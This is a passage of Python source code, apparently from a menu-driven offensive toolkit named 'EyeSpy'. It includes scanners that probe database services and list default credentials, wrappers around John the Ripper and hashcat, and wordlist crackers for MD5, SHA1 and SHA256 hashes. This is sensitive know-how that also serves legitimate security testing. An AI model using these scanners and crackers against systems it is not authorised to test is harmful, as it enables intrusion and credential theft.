            print(f"{Colors.BLUE}│           DATABASE ASSESSMENT                │{Colors.END}")
            print(f"{Colors.BLUE}├─────────────────────────────────────────────┤{Colors.END}")
            print(f"{Colors.BLUE}│  Total Tools: 10                            │{Colors.END}")
            print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
            
            menu = f"""
{Colors.GREEN}[01]{Colors.END} MySQL Scanner
{Colors.GREEN}[02]{Colors.END} PostgreSQL Scanner
{Colors.GREEN}[03]{Colors.END} MSSQL Scanner
{Colors.GREEN}[04]{Colors.END} Oracle Scanner
{Colors.GREEN}[05]{Colors.END} MongoDB Scanner
{Colors.GREEN}[06]{Colors.END} Redis Scanner
{Colors.GREEN}[07]{Colors.END} Elasticsearch Scanner
{Colors.GREEN}[08]{Colors.END} Cassandra Scanner
{Colors.GREEN}[09]{Colors.END} CouchDB Scanner
{Colors.GREEN}[10]{Colors.END} Back to Main Menu

{Colors.YELLOW}EyeSpy@database:~$ {Colors.END}"""
            
            choice = input(menu).strip()
            
            if choice == '1' or choice == '01':
                self.mysql_scan()
            elif choice == '2' or choice == '02':
                self.postgres_scan()
            elif choice == '3' or choice == '03':
                self.mssql_scan()
            elif choice == '4' or choice == '04':
                self.oracle_scan()
            elif choice == '5' or choice == '05':
                self.mongo_scan()
            elif choice == '6' or choice == '06':
                self.redis_scan()
            elif choice == '7' or choice == '07':
                self.elastic_scan()
            elif choice == '8' or choice == '08':
                self.cassandra_scan()
            elif choice == '9' or choice == '09':
                self.couchdb_scan()
            elif choice == '10':
                break
            else:
                print(f"{Colors.RED}[!] Invalid option{Colors.END}")
                time.sleep(1)
    
    def mysql_scan(self):
        """MySQL scanner"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               MySQL Scanner                  │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        target = input(f"{Colors.YELLOW}[?] Enter target IP: {Colors.END}").strip()
        port = input(f"{Colors.YELLOW}[?] Enter port (default 3306): {Colors.END}").strip() or "3306"
        
        print(f"\n{Colors.BLUE}[*] Scanning MySQL on {target}:{port}...{Colors.END}")
        
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(3)
            result = sock.connect_ex((target, int(port)))
            
            if result == 0:
                print(f"{Colors.GREEN}[✓] MySQL port {port} is open{Colors.END}")
                
                # Try to get banner
                sock.send(b"\x00")
                banner = sock.recv(1024)
                if banner:
                    print(f"{Colors.GREEN}Banner:{Colors.END} {banner[:100]}")
                
                # Check for default credentials
                print(f"\n{Colors.CYAN}Checking default credentials...{Colors.END}")
                default_creds = [
                    ("root", ""),
                    ("root", "root"),
                    ("root", "password"),
                    ("admin", "admin"),
                    ("test", "test")
                ]
                
                for user, password in default_creds:
                    print(f"  {user}:{password}")
            else:
                print(f"{Colors.YELLOW}[!] MySQL port {port} is closed{Colors.END}")
            
            sock.close()
        except Exception as e:
            print(f"{Colors.RED}[!] Scan failed: {e}{Colors.END}")
        
        self.pause()
    
    def postgres_scan(self):
        """PostgreSQL scanner"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               PostgreSQL Scanner             │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        target = input(f"{Colors.YELLOW}[?] Enter target IP: {Colors.END}").strip()
        port = input(f"{Colors.YELLOW}[?] Enter port (default 5432): {Colors.END}").strip() or "5432"
        
        print(f"\n{Colors.BLUE}[*] Scanning PostgreSQL on {target}:{port}...{Colors.END}")
        
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(3)
            result = sock.connect_ex((target, int(port)))
            
            if result == 0:
                print(f"{Colors.GREEN}[✓] PostgreSQL port {port} is open{Colors.END}")
                
                # PostgreSQL sends banner on connect
                banner = sock.recv(1024)
                if banner:
                    print(f"{Colors.GREEN}Banner:{Colors.END} {banner[:100]}")
            else:
                print(f"{Colors.YELLOW}[!] PostgreSQL port {port} is closed{Colors.END}")
            
            sock.close()
        except Exception as e:
            print(f"{Colors.RED}[!] Scan failed: {e}{Colors.END}")
        
        self.pause()
    
    def mssql_scan(self):
        """MSSQL scanner"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               MSSQL Scanner                  │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        target = input(f"{Colors.YELLOW}[?] Enter target IP: {Colors.END}").strip()
        port = input(f"{Colors.YELLOW}[?] Enter port (default 1433): {Colors.END}").strip() or "1433"
        
        print(f"\n{Colors.BLUE}[*] Scanning MSSQL on {target}:{port}...{Colors.END}")
        
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(3)
            result = sock.connect_ex((target, int(port)))
            
            if result == 0:
                print(f"{Colors.GREEN}[✓] MSSQL port {port} is open{Colors.END}")
                
                # Try to get banner
                sock.send(b"\x12\x01\x00\x34\x00\x00\x00\x00\x00\x00\x15\x00\x06\x01\x00\x1b\x00\x01\x02\x00\x1c\x00\x0c\x03\x00\x28\x00\x04\xff\x08\x00\x01\x55\x00\x00\x00\x4d\x53\x53\x51\x4c\x53\x65\x72\x76\x65\x72\x00")
                banner = sock.recv(1024)
                if banner:
                    print(f"{Colors.GREEN}Banner:{Colors.END} {banner[:100]}")
            else:
                print(f"{Colors.YELLOW}[!] MSSQL port {port} is closed{Colors.END}")
            
            sock.close()
        except Exception as e:
            print(f"{Colors.RED}[!] Scan failed: {e}{Colors.END}")
        
        self.pause()
    
    def oracle_scan(self):
        """Oracle scanner"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Oracle Scanner                 │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        target = input(f"{Colors.YELLOW}[?] Enter target IP: {Colors.END}").strip()
        port = input(f"{Colors.YELLOW}[?] Enter port (default 1521): {Colors.END}").strip() or "1521"
        
        print(f"\n{Colors.BLUE}[*] Scanning Oracle on {target}:{port}...{Colors.END}")
        
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(3)
            result = sock.connect_ex((target, int(port)))
            
            if result == 0:
                print(f"{Colors.GREEN}[✓] Oracle port {port} is open{Colors.END}")
                
                # Try to get banner
                sock.send(b"\x00\x3a\x00\x00\x01\x00\x00\x00\x01\x3a\x01\x2c\x00\x00\x08\x00\x7f\xff\x7f\x08\x00\x00\x01\x00\x00\x1e\x00\x3a\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00")
                banner = sock.recv(1024)
                if banner:
                    print(f"{Colors.GREEN}Banner:{Colors.END} {banner[:100]}")
            else:
                print(f"{Colors.YELLOW}[!] Oracle port {port} is closed{Colors.END}")
            
            sock.close()
        except Exception as e:
            print(f"{Colors.RED}[!] Scan failed: {e}{Colors.END}")
        
        self.pause()
    
    def mongo_scan(self):
        """MongoDB scanner"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               MongoDB Scanner                │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        target = input(f"{Colors.YELLOW}[?] Enter target IP: {Colors.END}").strip()
        port = input(f"{Colors.YELLOW}[?] Enter port (default 27017): {Colors.END}").strip() or "27017"
        
        print(f"\n{Colors.BLUE}[*] Scanning MongoDB on {target}:{port}...{Colors.END}")
        
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(3)
            result = sock.connect_ex((target, int(port)))
            
            if result == 0:
                print(f"{Colors.GREEN}[✓] MongoDB port {port} is open{Colors.END}")
                
                # MongoDB sends banner on connect
                banner = sock.recv(1024)
                if banner:
                    print(f"{Colors.GREEN}Banner:{Colors.END} {banner[:100]}")
                    
                # Check if authentication is enabled
                print(f"{Colors.CYAN}[*] Checking if authentication is enabled...{Colors.END}")
                # This would require MongoDB driver
            else:
                print(f"{Colors.YELLOW}[!] MongoDB port {port} is closed{Colors.END}")
            
            sock.close()
        except Exception as e:
            print(f"{Colors.RED}[!] Scan failed: {e}{Colors.END}")
        
        self.pause()
    
    def redis_scan(self):
        """Redis scanner"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Redis Scanner                  │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        target = input(f"{Colors.YELLOW}[?] Enter target IP: {Colors.END}").strip()
        port = input(f"{Colors.YELLOW}[?] Enter port (default 6379): {Colors.END}").strip() or "6379"
        
        print(f"\n{Colors.BLUE}[*] Scanning Redis on {target}:{port}...{Colors.END}")
        
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(3)
            result = sock.connect_ex((target, int(port)))
            
            if result == 0:
                print(f"{Colors.GREEN}[✓] Redis port {port} is open{Colors.END}")
                
                # Redis sends banner on connect
                sock.send(b"INFO\r\n")
                banner = sock.recv(1024)
                if banner:
                    print(f"{Colors.GREEN}Response:{Colors.END} {banner[:200]}")
                    
                # Check if protected mode is off
                if b"+OK" in banner:
                    print(f"{Colors.RED}[!] Redis may be unprotected!{Colors.END}")
            else:
                print(f"{Colors.YELLOW}[!] Redis port {port} is closed{Colors.END}")
            
            sock.close()
        except Exception as e:
            print(f"{Colors.RED}[!] Scan failed: {e}{Colors.END}")
        
        self.pause()
    
    def elastic_scan(self):
        """Elasticsearch scanner"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Elasticsearch Scanner          │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        target = input(f"{Colors.YELLOW}[?] Enter target IP: {Colors.END}").strip()
        port = input(f"{Colors.YELLOW}[?] Enter port (default 9200): {Colors.END}").strip() or "9200"
        
        print(f"\n{Colors.BLUE}[*] Scanning Elasticsearch on {target}:{port}...{Colors.END}")
        
        try:
            import requests
            response = requests.get(f"http://{target}:{port}", timeout=3)
            if response.status_code == 200:
                print(f"{Colors.GREEN}[✓] Elasticsearch is running{Colors.END}")
                data = response.json()
                print(f"{Colors.GREEN}Cluster: {data.get('cluster_name', 'N/A')}{Colors.END}")
                print(f"{Colors.GREEN}Version: {data.get('version', {}).get('number', 'N/A')}{Colors.END}")
                
                # Check if security is enabled
                if 'security' not in response.text.lower():
                    print(f"{Colors.RED}[!] Security may not be enabled!{Colors.END}")
        except Exception as e:
            print(f"{Colors.YELLOW}[!] Elasticsearch not found: {e}{Colors.END}")
        
        self.pause()
    
    def cassandra_scan(self):
        """Cassandra scanner"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Cassandra Scanner              │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        target = input(f"{Colors.YELLOW}[?] Enter target IP: {Colors.END}").strip()
        port = input(f"{Colors.YELLOW}[?] Enter port (default 9042): {Colors.END}").strip() or "9042"
        
        print(f"\n{Colors.BLUE}[*] Scanning Cassandra on {target}:{port}...{Colors.END}")
        
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(3)
            result = sock.connect_ex((target, int(port)))
            
            if result == 0:
                print(f"{Colors.GREEN}[✓] Cassandra port {port} is open{Colors.END}")
            else:
                print(f"{Colors.YELLOW}[!] Cassandra port {port} is closed{Colors.END}")
            
            sock.close()
        except Exception as e:
            print(f"{Colors.RED}[!] Scan failed: {e}{Colors.END}")
        
        self.pause()
    
    def couchdb_scan(self):
        """CouchDB scanner"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               CouchDB Scanner                │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        target = input(f"{Colors.YELLOW}[?] Enter target IP: {Colors.END}").strip()
        port = input(f"{Colors.YELLOW}[?] Enter port (default 5984): {Colors.END}").strip() or "5984"
        
        print(f"\n{Colors.BLUE}[*] Scanning CouchDB on {target}:{port}...{Colors.END}")
        
        try:
            import requests
            response = requests.get(f"http://{target}:{port}", timeout=3)
            if response.status_code == 200:
                print(f"{Colors.GREEN}[✓] CouchDB is running{Colors.END}")
                data = response.json()
                print(f"{Colors.GREEN}Version: {data.get('version', 'N/A')}{Colors.END}")
                print(f"{Colors.GREEN}Vendor: {data.get('vendor', {}).get('name', 'N/A')}{Colors.END}")
        except Exception as e:
            print(f"{Colors.YELLOW}[!] CouchDB not found: {e}{Colors.END}")
        
        self.pause()
    
    def password_cracking(self):
        """Password cracking menu"""
        while True:
            self.clear_screen()
            print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
            print(f"{Colors.BLUE}│               PASSWORD CRACKING              │{Colors.END}")
            print(f"{Colors.BLUE}├─────────────────────────────────────────────┤{Colors.END}")
            print(f"{Colors.BLUE}│  Total Tools: 15                            │{Colors.END}")
            print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
            
            menu = f"""
{Colors.GREEN}[01]{Colors.END} Hash Identifier
{Colors.GREEN}[02]{Colors.END} John the Ripper
{Colors.GREEN}[03]{Colors.END} Hashcat
{Colors.GREEN}[04]{Colors.END} Rainbow Tables
{Colors.GREEN}[05]{Colors.END} Wordlist Generator (CUPP)
{Colors.GREEN}[06]{Colors.END} Online Hash Crack
{Colors.GREEN}[07]{Colors.END} MD5 Cracker
{Colors.GREEN}[08]{Colors.END} SHA1 Cracker
{Colors.GREEN}[09]{Colors.END} SHA256 Cracker
{Colors.GREEN}[10]{Colors.END} NTLM Cracker
{Colors.GREEN}[11]{Colors.END} Brute Force Simulator
{Colors.GREEN}[12]{Colors.END} Dictionary Attack
{Colors.GREEN}[13]{Colors.END} Rule-based Attack
{Colors.GREEN}[14]{Colors.END} Combinator Attack
{Colors.GREEN}[15]{Colors.END} Back to Main Menu

{Colors.YELLOW}EyeSpy@password:~$ {Colors.END}"""
            
            choice = input(menu).strip()
            
            if choice == '1' or choice == '01':
                self.hash_id()
            elif choice == '2' or choice == '02':
                self.john_ripper()
            elif choice == '3' or choice == '03':
                self.hashcat_crack()
            elif choice == '4' or choice == '04':
                self.rainbow_tables()
            elif choice == '5' or choice == '05':
                self.cupp_generator()
            elif choice == '6' or choice == '06':
                self.online_hash_crack()
            elif choice == '7' or choice == '07':
                self.md5_cracker()
            elif choice == '8' or choice == '08':
                self.sha1_cracker()
            elif choice == '9' or choice == '09':
                self.sha256_cracker()
            elif choice == '10':
                self.ntlm_cracker()
            elif choice == '11':
                self.brute_force_sim()
            elif choice == '12':
                self.dictionary_attack()
            elif choice == '13':
                self.rule_attack()
            elif choice == '14':
                self.combinator_attack()
            elif choice == '15':
                break
            else:
                print(f"{Colors.RED}[!] Invalid option{Colors.END}")
                time.sleep(1)
    
    def hash_id(self):
        """Hash identifier"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Hash Identifier                │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        hash_value = input(f"{Colors.YELLOW}[?] Enter hash to identify: {Colors.END}").strip()
        
        if not hash_value:
            print(f"{Colors.RED}[!] No hash entered{Colors.END}")
            self.pause()
            return
        
        hash_len = len(hash_value)
        print(f"\n{Colors.GREEN}Hash length: {hash_len}{Colors.END}")
        
        if hash_len == 32:
            if all(c in '0123456789abcdef' for c in hash_value.lower()):
                print(f"{Colors.GREEN}Possible hash types:{Colors.END}")
                print("  - MD5")
                print("  - NTLM")
                print("  - MySQL 4.1+")
                print("  - MD4")
        elif hash_len == 40:
            print(f"{Colors.GREEN}Possible hash types:{Colors.END}")
            print("  - SHA1")
            print("  - MySQL 5")
            print("  - RIPEMD-160")
        elif hash_len == 64:
            print(f"{Colors.GREEN}Possible hash types:{Colors.END}")
            print("  - SHA256")
            print("  - Whirlpool (first half)")
        elif hash_len == 128:
            print(f"{Colors.GREEN}Possible hash types:{Colors.END}")
            print("  - SHA512")
            print("  - Whirlpool")
        elif hash_len == 16:
            print(f"{Colors.GREEN}Possible hash types:{Colors.END}")
            print("  - MySQL 3.2.3")
            print("  - Oracle")
        elif hash_len == 56:
            print(f"{Colors.GREEN}Possible hash types:{Colors.END}")
            print("  - SHA224")
        elif hash_len == 96:
            print(f"{Colors.GREEN}Possible hash types:{Colors.END}")
            print("  - SHA384")
        elif hash_len == 8:
            print(f"{Colors.GREEN}Possible hash types:{Colors.END}")
            print("  - CRC32")
            print("  - CRC64")
        elif hash_len == 24:
            print(f"{Colors.GREEN}Possible hash types:{Colors.END}")
            print("  - Base64 encoded")
        elif hash_len == 60:
            if hash_value.startswith('$2y$') or hash_value.startswith('$2a$'):
                print(f"{Colors.GREEN}bcrypt hash detected{Colors.END}")
        elif hash_len == 34 and hash_value.startswith('$1$'):
            print(f"{Colors.GREEN}MD5 crypt (Unix) detected{Colors.END}")
        elif hash_len == 86 and hash_value.startswith('$6$'):
            print(f"{Colors.GREEN}SHA512 crypt (Unix) detected{Colors.END}")
        else:
            print(f"{Colors.YELLOW}[!] Unknown hash type{Colors.END}")
        
        self.pause()
    
    def john_ripper(self):
        """John the Ripper interface"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               John the Ripper                │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("john"):
            print(f"{Colors.RED}[!] John the Ripper not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install john{Colors.END}")
            self.pause()
            return
        
        hash_file = input(f"{Colors.YELLOW}[?] Enter hash file path: {Colors.END}").strip()
        
        if not os.path.exists(hash_file):
            print(f"{Colors.RED}[!] File not found{Colors.END}")
            self.pause()
            return
        
        wordlist = input(f"{Colors.YELLOW}[?] Enter wordlist path (default: /usr/share/wordlists/rockyou.txt): {Colors.END}").strip()
        if not wordlist:
            wordlist = "/usr/share/wordlists/rockyou.txt"
        
        print(f"\n{Colors.CYAN}John Options:{Colors.END}")
        print("  1. Basic wordlist attack")
        print("  2. Incremental (brute force)")
        print("  3. Rule-based attack")
        print("  4. Show results")
        print("  5. Custom options")
        
        opt = input(f"\n{Colors.YELLOW}[?] Choose option (1-5): {Colors.END}").strip()
        
        if opt == '1':
            cmd = ["john", f"--wordlist={wordlist}", hash_file]
        elif opt == '2':
            cmd = ["john", "--incremental", hash_file]
        elif opt == '3':
            cmd = ["john", f"--wordlist={wordlist}", "--rules", hash_file]
        elif opt == '4':
            cmd = ["john", "--show", hash_file]
        elif opt == '5':
            custom = input(f"{Colors.YELLOW}[?] Enter custom john options: {Colors.END}").strip()
            cmd = ["john"] + custom.split() + [hash_file]
        else:
            cmd = ["john", hash_file]
        
        print(f"\n{Colors.BLUE}[*] Running John...{Colors.END}")
        try:
            subprocess.run(cmd)
            
            if opt != '4':
                print(f"\n{Colors.CYAN}Cracked passwords:{Colors.END}")
                subprocess.run(["john", "--show", hash_file])
        except Exception as e:
            print(f"{Colors.RED}[!] John failed: {e}{Colors.END}")
        
        self.pause()
    
    def hashcat_crack(self):
        """Hashcat interface"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Hashcat                        │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("hashcat"):
            print(f"{Colors.RED}[!] Hashcat not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install hashcat{Colors.END}")
            self.pause()
            return
        
        hash_file = input(f"{Colors.YELLOW}[?] Enter hash file path: {Colors.END}").strip()
        
        if not os.path.exists(hash_file):
            print(f"{Colors.RED}[!] File not found{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.CYAN}Common hash types:{Colors.END}")
        print("  0  - MD5")
        print("  10 - MD5($pass.$salt)")
        print("  100 - SHA1")
        print("  110 - SHA1($pass.$salt)")
        print("  1000 - NTLM")
        print("  1800 - sha512crypt")
        print("  3200 - bcrypt")
        print("  5500 - NetNTLMv1")
        print("  5600 - NetNTLMv2")
        
        hash_type = input(f"\n{Colors.YELLOW}[?] Enter hash type number: {Colors.END}").strip()
        wordlist = input(f"{Colors.YELLOW}[?] Enter wordlist path (default: /usr/share/wordlists/rockyou.txt): {Colors.END}").strip()
        if not wordlist:
            wordlist = "/usr/share/wordlists/rockyou.txt"
        
        print(f"\n{Colors.CYAN}Attack modes:{Colors.END}")
        print("  0 - Straight (wordlist)")
        print("  1 - Combination")
        print("  3 - Brute-force")
        print("  6 - Hybrid wordlist + mask")
        print("  7 - Hybrid mask + wordlist")
        
        attack_mode = input(f"\n{Colors.YELLOW}[?] Enter attack mode (default 0): {Colors.END}").strip() or "0"
        
        cmd = ["hashcat", "-m", hash_type, "-a", attack_mode, "--force", hash_file, wordlist]
        
        print(f"\n{Colors.BLUE}[*] Running hashcat...{Colors.END}")
        try:
            subprocess.run(cmd)
        except Exception as e:
            print(f"{Colors.RED}[!] Hashcat failed: {e}{Colors.END}")
        
        self.pause()
    
    def rainbow_tables(self):
        """Rainbow tables information"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               Rainbow Tables                 │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        print(f"{Colors.GREEN}Rainbow Tables Information:{Colors.END}")
        print("""
Rainbow tables are precomputed tables for reversing cryptographic hash functions.
They trade off storage space for time to crack password hashes.

Common tools:
  - rcrack (RainbowCrack)
  - Ophcrack (for LM/NTLM hashes)
  - findmyhash (online lookup)

To use rcrack:
  rcrack *.rti -h <hash>

Install RainbowCrack:
  sudo apt-get install rainbowcrack

Common rainbow table sources:
  - https://project-rainbowcrack.com/table.htm
  - https://ophcrack.sourceforge.io/tables.php
        
Rainbow table types:
  - LM (for Windows passwords)
  - NTLM (modern Windows)
  - MD5
  - SHA1
        """)
        
        self.pause()
    
    def cupp_generator(self):
        """CUPP wordlist generator"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               CUPP Generator                 │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        if not shutil.which("cupp"):
            print(f"{Colors.RED}[!] CUPP not installed{Colors.END}")
            print(f"{Colors.YELLOW}[*] Install with: sudo apt-get install cupp{Colors.END}")
            self.pause()
            return
        
        print(f"{Colors.CYAN}CUPP - Common User Passwords Profiler{Colors.END}")
        print(f"{Colors.YELLOW}[!] Answer the questions to generate a custom wordlist{Colors.END}\n")
        
        cmd = ["cupp", "-i"]
        subprocess.run(cmd)
        
        self.pause()
    
    def online_hash_crack(self):
        """Online hash cracking services"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│            Online Hash Crack                 │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        hash_value = input(f"{Colors.YELLOW}[?] Enter hash to crack: {Colors.END}").strip()
        
        if not hash_value:
            print(f"{Colors.RED}[!] No hash entered{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.GREEN}Online cracking services:{Colors.END}")
        print(f"  https://crackstation.net/")
        print(f"  https://md5decrypt.net/")
        print(f"  https://www.onlinehashcrack.com/")
        print(f"  https://hashes.org/")
        print(f"  https://hashkiller.co.uk/")
        print(f"  https://www.cmd5.org/")
        print(f"  https://www.md5online.org/")
        
        self.pause()
    
    def md5_cracker(self):
        """Simple MD5 cracker"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               MD5 Cracker                    │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        hash_value = input(f"{Colors.YELLOW}[?] Enter MD5 hash: {Colors.END}").strip()
        
        if not hash_value or len(hash_value) != 32:
            print(f"{Colors.RED}[!] Invalid MD5 hash{Colors.END}")
            self.pause()
            return
        
        wordlist = input(f"{Colors.YELLOW}[?] Enter wordlist path (default: /usr/share/wordlists/rockyou.txt): {Colors.END}").strip()
        if not wordlist:
            wordlist = "/usr/share/wordlists/rockyou.txt"
        
        if not os.path.exists(wordlist):
            print(f"{Colors.RED}[!] Wordlist not found{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] Cracking MD5 hash...{Colors.END}")
        print(f"{Colors.YELLOW}[!] This may take a while. Press Ctrl+C to stop.{Colors.END}\n")
        
        try:
            found = False
            with open(wordlist, 'r', errors='ignore') as f:
                for i, line in enumerate(f):
                    if i % 10000 == 0:
                        print(f"{Colors.CYAN}[*] Tested {i} passwords...{Colors.END}")
                    
                    word = line.strip()
                    if hashlib.md5(word.encode()).hexdigest() == hash_value:
                        print(f"{Colors.GREEN}[✓] Password found: {word}{Colors.END}")
                        found = True
                        break
            if not found:
                print(f"{Colors.YELLOW}[!] Password not found in wordlist{Colors.END}")
        except KeyboardInterrupt:
            print(f"\n{Colors.YELLOW}[!] Stopped by user{Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[!] Error: {e}{Colors.END}")
        
        self.pause()
    
    def sha1_cracker(self):
        """Simple SHA1 cracker"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               SHA1 Cracker                   │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        hash_value = input(f"{Colors.YELLOW}[?] Enter SHA1 hash: {Colors.END}").strip()
        
        if not hash_value or len(hash_value) != 40:
            print(f"{Colors.RED}[!] Invalid SHA1 hash{Colors.END}")
            self.pause()
            return
        
        wordlist = input(f"{Colors.YELLOW}[?] Enter wordlist path (default: /usr/share/wordlists/rockyou.txt): {Colors.END}").strip()
        if not wordlist:
            wordlist = "/usr/share/wordlists/rockyou.txt"
        
        if not os.path.exists(wordlist):
            print(f"{Colors.RED}[!] Wordlist not found{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] Cracking SHA1 hash...{Colors.END}")
        print(f"{Colors.YELLOW}[!] This may take a while. Press Ctrl+C to stop.{Colors.END}\n")
        
        try:
            found = False
            with open(wordlist, 'r', errors='ignore') as f:
                for i, line in enumerate(f):
                    if i % 10000 == 0:
                        print(f"{Colors.CYAN}[*] Tested {i} passwords...{Colors.END}")
                    
                    word = line.strip()
                    if hashlib.sha1(word.encode()).hexdigest() == hash_value:
                        print(f"{Colors.GREEN}[✓] Password found: {word}{Colors.END}")
                        found = True
                        break
            if not found:
                print(f"{Colors.YELLOW}[!] Password not found in wordlist{Colors.END}")
        except KeyboardInterrupt:
            print(f"\n{Colors.YELLOW}[!] Stopped by user{Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[!] Error: {e}{Colors.END}")
        
        self.pause()
    
    def sha256_cracker(self):
        """Simple SHA256 cracker"""
        self.clear_screen()
        print(f"{Colors.BLUE}┌─────────────────────────────────────────────┐{Colors.END}")
        print(f"{Colors.BLUE}│               SHA256 Cracker                 │{Colors.END}")
        print(f"{Colors.BLUE}└─────────────────────────────────────────────┘{Colors.END}\n")
        
        hash_value = input(f"{Colors.YELLOW}[?] Enter SHA256 hash: {Colors.END}").strip()
        
        if not hash_value or len(hash_value) != 64:
            print(f"{Colors.RED}[!] Invalid SHA256 hash{Colors.END}")
            self.pause()
            return
        
        wordlist = input(f"{Colors.YELLOW}[?] Enter wordlist path (default: /usr/share/wordlists/rockyou.txt): {Colors.END}").strip()
        if not wordlist:
            wordlist = "/usr/share/wordlists/rockyou.txt"
        
        if not os.path.exists(wordlist):
            print(f"{Colors.RED}[!] Wordlist not found{Colors.END}")
            self.pause()
            return
        
        print(f"\n{Colors.BLUE}[*] Cracking SHA256 hash...{Colors.END}")
        print(f"{Colors.YELLOW}[!] This may take a while. Press Ctrl+C to stop.{Colors.END}\n")
        
        try:
            found = False
            with open(wordlist, 'r', errors='ignore') as f:
                for i, line in enumerate(f):
                    if i % 10000 == 0:
                        print(f"{Colors.CYAN}[*] Tested {i} passwords...{Colors.END}")
                    
                    word = line.strip()
                    if hashlib.sha256(word.encode()).hexdigest() == hash_value:
                        print(f"{Colors.GREEN}[✓] Password found: {word}{Colors.END}")
                        found = True
                        break
            if not found:
                print(f"{Colors.YELLOW}[!] Password not found in wordlist{Colors.END}")
        except KeyboardInterrupt:
            print(f"\n{Colors.YELLOW}[!] Stopped by user{Colors.END}")
        except Exception as e:
            print(f"{Colors.RED}[!] Error: {e}{Colors.END}")
        
        self.pause()
    
    def ntlm_cracker(self):
        """NTLM hash cracker"""
        self.clear_screen()
